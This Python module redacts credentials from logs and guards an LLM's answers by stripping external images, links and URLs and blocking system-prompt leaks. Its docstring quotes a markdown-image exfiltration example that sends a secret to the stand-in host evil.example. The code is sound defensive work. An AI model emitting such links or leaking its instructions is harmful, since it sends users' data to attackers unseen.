"""Redaction for logs and an output guard for model answers.

Two separate jobs:

1. ``redact_text`` / ``redact_mapping`` remove credentials and obvious personal data from
   anything that is about to be logged.
2. ``OutputGuard`` checks a generated answer before it is returned. It removes channels
   that could carry data out of the system without the user noticing: markdown images and
   links to external hosts (a classic exfiltration trick: the browser fetches
   ``![x](https://evil.example/?q=<secret>)`` on render), and leaks of the system prompt.
"""

from __future__ import annotations

import re
from collections.abc import Iterable, Mapping
from typing import Any
from urllib.parse import urlparse

from pydantic import BaseModel, Field

REDACTED = "[REDACTED]"

_SENSITIVE_KEYS = re.compile(
    # "token" but not token counts such as "input_tokens".
    r"(pass(word)?|secret|token(?!s\b)|api[_-]?key|authorization|cookie|credential|private[_-]?key|conn(ection)?_?str)",
    re.IGNORECASE,
)

_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    ("bearer", re.compile(r"(?i)bearer\s+[a-z0-9._~+/=-]{8,}")),
    ("jwt", re.compile(r"\beyJ[a-zA-Z0-9_-]{8,}\.[a-zA-Z0-9_-]{8,}\.[a-zA-Z0-9_-]{8,}\b")),
    ("openai_key", re.compile(r"\bsk-[A-Za-z0-9_-]{16,}\b")),
    ("azure_conn", re.compile(r"(?i)(AccountKey|SharedAccessKey|Password)=[^;\s]{8,}")),
    ("kv_assignment", re.compile(r"(?i)\b(api[_-]?key|secret|password|token)\s*[:=]\s*['\"]?[^\s'\",]{6,}")),
    ("card", re.compile(r"\b(?:\d[ -]?){13,16}\b")),
    ("email", re.compile(r"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b")),
]


def redact_text(text: str, *, keep_emails: bool = False) -> str:
    out = text
    for name, pattern in _PATTERNS:
        if keep_emails and name == "email":
            continue
        out = pattern.sub(REDACTED, out)
    return out


def redact_mapping(data: Any, _depth: int = 0) -> Any:
    """Recursively redact a log event. Values under sensitive key names are dropped entirely."""
    if _depth > 8:
        return REDACTED
    if isinstance(data, Mapping):
        out: dict[Any, Any] = {}
        for key, value in data.items():
            if isinstance(key, str) and _SENSITIVE_KEYS.search(key):
                out[key] = REDACTED
            else:
                out[key] = redact_mapping(value, _depth + 1)
        return out
    if isinstance(data, list | tuple):
        return type(data)(redact_mapping(v, _depth + 1) for v in data)
    if isinstance(data, str):
        return redact_text(data)
    return data


class OutputFinding(BaseModel):
    kind: str
    detail: str


class GuardedOutput(BaseModel):
    text: str
    findings: list[OutputFinding] = Field(default_factory=list)

    @property
    def modified(self) -> bool:
        return bool(self.findings)


_MD_IMAGE = re.compile(r"!\[[^\]]*\]\(([^)\s]+)[^)]*\)")
_MD_LINK = re.compile(r"(?<!!)\[([^\]]*)\]\(([^)\s]+)[^)]*\)")
_HTML_IMG = re.compile(r"<img\b[^>]*>", re.IGNORECASE)
_BARE_URL = re.compile(r"https?://[^\s)>\]]+", re.IGNORECASE)


class OutputGuard:
    """Strips exfiltration channels from model output.

    ``allowed_hosts`` lists hosts that answers may link to (empty by default: answers cite
    documents by id, so they have no reason to contain URLs at all).
    """

    def __init__(self, allowed_hosts: Iterable[str] = (), system_prompt_markers: Iterable[str] = ()):
        self.allowed_hosts = {h.lower() for h in allowed_hosts}
        self.markers = [m for m in system_prompt_markers if len(m) >= 12]

    def _allowed(self, url: str) -> bool:
        host = (urlparse(url).hostname or "").lower()
        return bool(host) and host in self.allowed_hosts

    def check(self, text: str) -> GuardedOutput:
        findings: list[OutputFinding] = []

        def _img(m: re.Match[str]) -> str:
            findings.append(OutputFinding(kind="markdown_image", detail=urlparse(m.group(1)).hostname or "?"))
            return "[image removed]"

        def _link(m: re.Match[str]) -> str:
            label, url = m.group(1), m.group(2)
            if url.startswith(("http://", "https://")) and not self._allowed(url):
                findings.append(OutputFinding(kind="external_link", detail=urlparse(url).hostname or "?"))
                return label
            return m.group(0)

        def _bare(m: re.Match[str]) -> str:
            url = m.group(0)
            if self._allowed(url):
                return url
            findings.append(OutputFinding(kind="external_url", detail=urlparse(url).hostname or "?"))
            return "[link removed]"

        out = _MD_IMAGE.sub(_img, text)
        if _HTML_IMG.search(out):
            findings.append(OutputFinding(kind="html_image", detail="img tag"))
            out = _HTML_IMG.sub("[image removed]", out)
        out = _MD_LINK.sub(_link, out)
        out = _BARE_URL.sub(_bare, out)

        lowered = out.lower()
        for marker in self.markers:
            if marker.lower() in lowered:
                findings.append(OutputFinding(kind="system_prompt_leak", detail=marker[:24]))
                out = "I can't share my internal instructions. Please ask a question about your documents."
                break

        redacted = redact_text(out, keep_emails=True)
        if redacted != out:
            findings.append(OutputFinding(kind="secret_in_output", detail="credential-like value"))
        return GuardedOutput(text=redacted, findings=findings)
